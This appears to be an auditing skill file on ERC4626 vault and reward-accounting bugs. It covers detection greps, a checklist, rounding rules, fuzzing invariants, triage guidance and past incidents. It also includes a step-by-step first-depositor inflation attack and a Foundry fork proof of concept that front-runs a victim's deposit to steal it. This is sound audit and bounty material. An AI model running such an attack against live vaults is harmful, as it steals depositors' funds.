---
name: vault_share_accounting
description: "Share and accounting math bugs: ERC4626 inflation and first-depositor attack, rounding direction, precision loss, reward accumulators, donation manipulation, withdrawal queues; invariant fuzzing."
---

# Vault, Share and Reward Accounting

Any contract that turns deposits into shares (ERC4626 vaults, cTokens, LP tokens, staking, rebasing
wrappers, restaking pools, yield aggregators) maintains `shares ↔ assets`. Bugs here are
arithmetic and ordering mistakes, and they directly create or destroy value. Real when an
attacker (or a victim's normal deposit) yields a measurable asset loss/theft, frozen funds, or
insolvency (`sum of claims > assets`). Noise: 1-wei dust losses nobody can monetise, rounding
that favours the protocol, or "first depositor" attacks on a vault that mints dead shares at
deploy or is initialised atomically by the deployer. Pair with `oracle_manipulation`
when the share price is used as a price.

## Where it hides

- ERC4626 vaults (OZ, Solmate, Solady, custom), including 4626 wrappers over Aave/Compound/Morpho/Convex positions.
- Compound v2 forks (`exchangeRate = (cash + borrows - reserves)/totalSupply`), new/empty markets.
- Staking/gauge contracts (`rewardPerTokenStored`, MasterChef `accRewardPerShare`), reward streams (Synthetix `StakingRewards`).
- Liquid (re)staking: shares of pooled ETH, withdrawal queues, slashing accounting.
- Lending debt shares (Aave `scaledBalance`, Morpho `borrowShares`), interest indices.
- Vesting, NFT-position vaults, auto-compounders (`harvest` → `deposit`), rebasing/`gons` tokens.

## Detection

```bash
grep -rnE "totalSupply\(\)\s*==\s*0|convertToShares|convertToAssets|previewDeposit|previewRedeem|mulDiv|\.mulDivDown|\.mulDivUp|rewardPerToken|accRewardPerShare|exchangeRate|totalAssets" src/
grep -rnE "balanceOf\(address\(this\)\)" src/        # donation-sensitive accounting
slither . --detect divide-before-multiply,incorrect-equality,unchecked-transfer,arbitrary-send-erc20
slither . --print vars-and-auth ; slither . --print function-summary
```

Checklist and what each means:

| Check | Why it matters |
|---|---|
| `totalAssets()` uses `asset.balanceOf(address(this))` | anyone can donate to move share price; also breaks if tokens are rebasing/fee-on-transfer |
| `shares = assets * totalSupply / totalAssets` with `totalSupply == 0` branch returning `assets` | first-depositor inflation unless virtual offset/dead shares |
| `deposit` rounds `shares` **up** or `withdraw` rounds `shares` **down** | vault rounds in the user's favour: repeated tiny ops drain; ERC4626 spec: deposit/redeem round down, mint/withdraw round up |
| `mulDivDown` where the result is a **fee/debt owed** | should round up (against user) |
| Division before multiplication (`a / b * c`) | precision loss; Slither flags it |
| `assets * 1e18 / x` with token decimals 6 vs 18 | decimal mismatch scale errors; USDC (6) shares with `decimals() == 18` |
| `previewX` differs from the real `X` | breaks ERC4626 integrators (and often signals a bug in one of them) |
| `maxDeposit/maxWithdraw` ignore caps or pause | integrations revert; funds frozen |
| `totalAssets` stale (strategy value not updated), `harvest` lags | deposit before the report, withdraw after → steal yield |
| Reward index updated **after** balance change | late depositor gets past rewards |
| Reward `claim` doesn't update `userRewardPerTokenPaid` | repeated claim |
| Reward token == staking token, `balanceOf` used for both | double counting, rewards eat principal |
| Withdraw path uses current price for shares but pays from an illiquid strategy | last withdrawer stuck; run-on-the-bank |
| Fee taken in shares with `totalSupply` read before the mint | fee diluted wrongly |

Triage a "first depositor" candidate:
1. Is the vault guaranteed non-empty before users can deposit (deploy script deposits, dead shares minted in constructor, `minimumShares`)? Check the **deployment transaction**: `cast logs`/Etherscan internal txs.
2. Is the asset donatable? Pure internal accounting (`totalAssets` is a state variable updated on deposit/withdraw only) is immune to donation.
3. Can the attacker also front-run the first deposit (a mempool race, or a new market/new cToken creation permissionless)? If creation and first deposit are atomic via a factory, it's invalid.

## ERC4626 inflation (first-depositor) attack

Vulnerable (OZ ≤ 4.8 / naive vault):

```solidity
function convertToShares(uint256 a) public view returns (uint256) {
    uint256 s = totalSupply();
    return s == 0 ? a : a * s / totalAssets();         // rounds down
}
```

Attack (empty vault, victim deposit `V` pending in the mempool):
1. Attacker `deposit(1)` → 1 share.
2. Attacker front-runs victim: `asset.transfer(vault, V)` (donation). Share price = `V+1` per share.
3. Victim `deposit(V)` → `V * 1 / (V+1) = 0` shares. Victim loses `V`.
4. Attacker `redeem(1)` → gets `2V+1`. Net gain ≈ `V` less 1 wei and gas.

Partial variant (victim deposit `V` where `1 < V < donation`): victim gets `floor(V/price)` shares, losing up to 50% to rounding; attacker repeats to bleed value.

## Rounding direction rules

Always round **against the actor** and **in favour of the pool**:

| Operation | Round | Reason |
|---|---|---|
| `deposit(assets)` → shares minted | down | user gets fewer shares |
| `mint(shares)` → assets pulled | up | user pays more |
| `withdraw(assets)` → shares burned | up | user burns more |
| `redeem(shares)` → assets paid | down | user gets less |

## Precision loss and decimals

- Division before multiplication: `(a / b) * c` loses `a mod b`. Fix: `a * c / b` with `mulDiv` to avoid overflow.
- Percent math in basis points with small amounts: `fee = amount * 30 / 10000` is 0 when `amount < 334`. Batch many tiny operations to avoid a fee (fee evasion) — Medium/Low unless monetisable.
- Token decimals: USDC/USDT 6, WBTC 8, DAI 18, some 2 (GUSD) and >18. Check: `10 ** (18 - decimals)` underflow when decimals > 18; hard-coded `1e18` on 6-decimal assets; `shares` decimals derived from `asset.decimals()` (OZ 4.9+: `decimals() + _decimalsOffset()`).
- Mixing rate precision: 1e18 index × 1e27 ray × 1e8 price; track units in comments or typed wrappers.
- Scaling a state variable on migration (v1 → v2 token decimals/`totalSupply` mismatch).
- Rebasing and fee-on-transfer tokens: `amount` received ≠ `amount` requested; compute `balanceAfter - balanceBefore`. stETH transfers can move 1–2 wei less (shares rounding). Vaults that credit `amount` instead of received leak value to the first withdrawer.
- Unchecked blocks and `unchecked` math in share conversions; casts to `uint128/uint96` that truncate silently (`SafeCast` missing).

## Reward-per-token accumulators

Synthetix-pattern correct form:

```solidity
modifier updateReward(address a) {
    rewardPerTokenStored = rewardPerToken();   // global index BEFORE any balance change
    lastUpdateTime = lastTimeRewardApplicable();
    if (a != address(0)) { rewards[a] = earned(a); userRewardPerTokenPaid[a] = rewardPerTokenStored; }
    _;
}
function rewardPerToken() public view returns (uint256) {
    if (totalSupply == 0) return rewardPerTokenStored;        // when empty, rewards accrued with no stakers are lost/stuck (check!)
    return rewardPerTokenStored + (lastTimeRewardApplicable() - lastUpdateTime) * rewardRate * 1e18 / totalSupply;
}
```

## Share price manipulation via donation and withdrawal queues

- **Donation**: `balanceOf`-based accounting. Effects: (1) inflation attack above, (2) liquidation of other users when share price is a collateral price (sUSD/vault share used by lending market), (3) bricking: donation makes `deposit` revert by overflow or `previewDeposit` zero, (4) `totalAssets` exceeds cap so deposits revert.

## Fee accounting errors

- Management fee on `totalAssets` charged on `deposit` instead of on time elapsed (`lastFeeTimestamp` not updated → charged twice, or never).
- Performance fee on all-time-high without a high-water mark: fee charged on recovered losses; or HWM per share vs per user.
- Fee shares minted with price after minting (`sharesForFee = fee * totalSupply / (totalAssets - fee)`; off-by-one in denominators makes fee larger).
- Fees accrue in assets but are never subtracted from `totalAssets` → insolvency: sum of claims exceeds assets.
- Protocol-fee `kLast` (Uniswap v2): `feeTo` change resets `kLast`; skipped `_mintFee` on first LP.
- Entry/exit fees taken from `assets` but share price computed on the gross → fee goes to existing holders vs protocol, mismatch with `previewDeposit`.
- Fee-on-transfer assets: `fee` computed before the transfer; collected fee exceeds balance.

## Exploitation: Foundry fork PoC (inflation attack)

```solidity
// forge test --fork-url $RPC --fork-block-number N -vvv
contract InflationPoC is Test {
    IVault vault = IVault(0x...);           // target (empty or newly listed market)
    IERC20 asset = IERC20(vault.asset());
    address attacker = makeAddr("attacker"); address victim = makeAddr("victim");

    function setUp() public {
        vm.createSelectFork(vm.envString("RPC"), N);
        require(vault.totalSupply() == 0 || vault.totalAssets() < 1e6, "not empty at this block");
        deal(address(asset), attacker, 20_000e6); deal(address(asset), victim, 10_000e6);
    }
    function test_inflation() public {
        vm.startPrank(attacker);
        asset.approve(address(vault), type(uint256).max);
        vault.deposit(1, attacker);                         // 1 wei share
        asset.transfer(address(vault), 10_000e6);           // donation
        vm.stopPrank();
        vm.startPrank(victim);                              // victim's normal deposit (front-run in prod)
        asset.approve(address(vault), type(uint256).max);
        uint256 vs = vault.deposit(10_000e6, victim);
        vm.stopPrank();
        console.log("victim shares", vs);
        vm.prank(attacker); uint256 out = vault.redeem(vault.balanceOf(attacker), attacker, attacker);
        console.log("attacker in 10001e6 donate+1, out", out);
        assertGt(out, 10_001e6);                            // attacker profit
        assertLt(vault.convertToAssets(vs), 10_000e6 / 2);  // victim loss
    }
}
```

For permissionless deployments the PoC should show the vault creation block and that nothing was deposited before the victim in the real chain history, or that the factory allows a gap.

Rounding drain PoC loop: `for (i<N) vault.withdraw(1, me, me)` after pumping share price to `P`; log net asset gain vs gas, and show positive.

## Invariants (fuzzing)

Foundry invariant test (stateful, with handler):

```solidity
contract Handler is Test {
    Vault v; IERC20 a; address[] actors;
    uint256 public ghostDeposited; uint256 public ghostWithdrawn;
    function deposit(uint256 seed, uint256 amt) external { /* bound, prank actor, track */ }
    function redeem(uint256 seed, uint256 sh) external { /* ... */ }
    function donate(uint256 amt) external { /* direct transfer to vault */ }
    function warp(uint256 dt) external { vm.warp(block.timestamp + bound(dt, 0, 30 days)); }
}
contract VaultInvariants is Test {
    function invariant_solvent() public { assertGe(vault.totalAssets(), vault.convertToAssets(vault.totalSupply()) - tolerance); }
    function invariant_noFreeAssets() public { assertLe(h.ghostWithdrawn(), h.ghostDeposited() + h.donated()); }
    function invariant_sharePriceMonotone() public { assertGe(vault.convertToAssets(1e18), lastPrice); lastPrice = vault.convertToAssets(1e18); } // only if no losses are modelled
    function invariant_roundTrip() public { /* redeem(deposit(x)) <= x for every actor */ }
}
```

## Variants and edge cases

- Solidity ≥ 0.8: overflow reverts (DoS) rather than wraps; `unchecked` is the exception. `mulDiv` (OZ `Math.mulDiv`, Solmate `FixedPointMathLib.mulDivDown/Up`) is safe for 512-bit intermediates; plain `a * b / c` overflow-reverts for large values.
- OpenZeppelin: ≤ 4.8 ERC4626 no offset; 4.9 introduces `_decimalsOffset`; 5.x uses `Math.Rounding.Floor/Ceil` enum (4.x `Down/Up`). Solmate's ERC4626 has no inflation defence at all. Solady has `_decimalsOffset` and dead-share guidance.
- L2/non-EVM-equivalent chains: `PUSH0`/compiler flags irrelevant to math; fee-on-transfer tokens and rebasing stETH-like (wstETH on L2s is a standard ERC20) differ per chain.
- Token quirks: USDT `approve` non-zero→non-zero reverts; blacklist (USDC) makes withdraw queue head revert; ERC777 hooks; tokens with transfer fee (STA, PAXG); rebases (AMPL, stETH shares).
- ERC4626 `deposit` where `receiver != msg.sender` and allowance edge: `withdraw(owner)` with allowance not decremented, or decremented when `owner == msg.sender`.
- ERC7540 async vaults (request/claim): claimable state double count; operator approvals.

## Tooling (sandbox)

`forge test` (fuzz + invariant), `echidna`, `medusa`, `halmos`, `slither` (detectors above), `slither-check-erc . Vault --erc ERC4626` for interface conformance, `cast call`/`cast run` for replays. Deployment checks: `cast logs --from-block $B --to-block $B2 --address $VAULT "Deposit(address,address,uint256,uint256)"` (first deposit and the dead-share mint). Never broadcast.

## Proof standard and triage reality

- Show numbers: attacker spend, victim loss in asset units and USD, at the fork block, and demonstrate the empty/low-liquidity precondition holds *on the live deployment* (or the factory path that allows it). A bounty-level inflation finding on an already-seeded vault is invalid.
- Severity: theft of user deposits via front-run = High/Critical (C4/Sherlock High if victim can't protect with slippage; Medium when it needs a front-run of a specific tx and users can use `minShares`). Permanent freeze / insolvency = High. Rounding dust < gas = Low/Invalid.
- Common invalid reasons: admin must create the vault empty, depositors can pass `minShares`, token excluded from scope, rounding favours protocol, rebasing token unsupported, known issue (check prior audit PDFs for "first depositor").

## Tells from real findings

- Zellic: Mitosis `EOLVault`/`MatrixVault` — first-depositor inflation via missing `_decimalsOffset` override on an OZ ERC4626 (High). (Zellic report: Mitosis, High)
- Zellic: Perennial `Vault.sol` — ERC4626 inflation where the attacker recovers more than donated by stealing from the first depositor (Critical). (Zellic report: Perennial, Critical)
- Cyfrin CodeHawks BriVault First Flight: several High submissions on first-depositor share inflation; at least one judged valid. (CodeHawks 2025-11 BriVault)
- Compound-fork empty markets: Hundred Finance (Apr 2023, ~$7M), Onyx (Nov 2023, ~$2M), Sonne Finance (May 2024, ~$20M, newly listed empty VELO market whose listing and seeding were not atomic). (Incident: Hundred / Onyx / Sonne)
- Euler donation attack (`donateToReserves` without a health check), Mar 2023, ~$197M, funds later returned. (Incident: Euler, 2023-03-13)
- OZ and others documented that the 1-wei attack is mitigated by virtual shares with decimals offset; their post "A Novel Defense Against ERC4626 Inflation Attacks" shows the cost ratio. (OpenZeppelin blog)
- Balancer V2 composable stable pools 2025: rounding in scaling (`_upscale`/`_downscale` direction) in exact-out swaps combined with rate providers and low liquidity let attackers extract ~$100M+; the root cause was rounding in the wrong direction on exact-out swaps. See `amm_dex_math`. (Incident: Balancer V2, 2025-11-03, ~$95–128M reported)

## Reference files

Longer material moved out of this file word for word. Load one when you need it, e.g. `references/erc4626_inflation_first_deposito.md`:

- `references/erc4626_inflation_first_deposito.md` — the rest of "ERC4626 inflation (first-depositor) attack" (the later part of that section).
- `references/rounding_direction_rules.md` — the rest of "Rounding direction rules" (the later part of that section).
- `references/reward_per_token_accumulators.md` — the rest of "Reward-per-token accumulators" (the later part of that section).
- `references/share_price_manipulation_via_don.md` — the rest of "Share price manipulation via donation and withdrawal queues" (the later part of that section).
- `references/invariants_fuzzing.md` — the rest of "Invariants (fuzzing)" (the later part of that section).
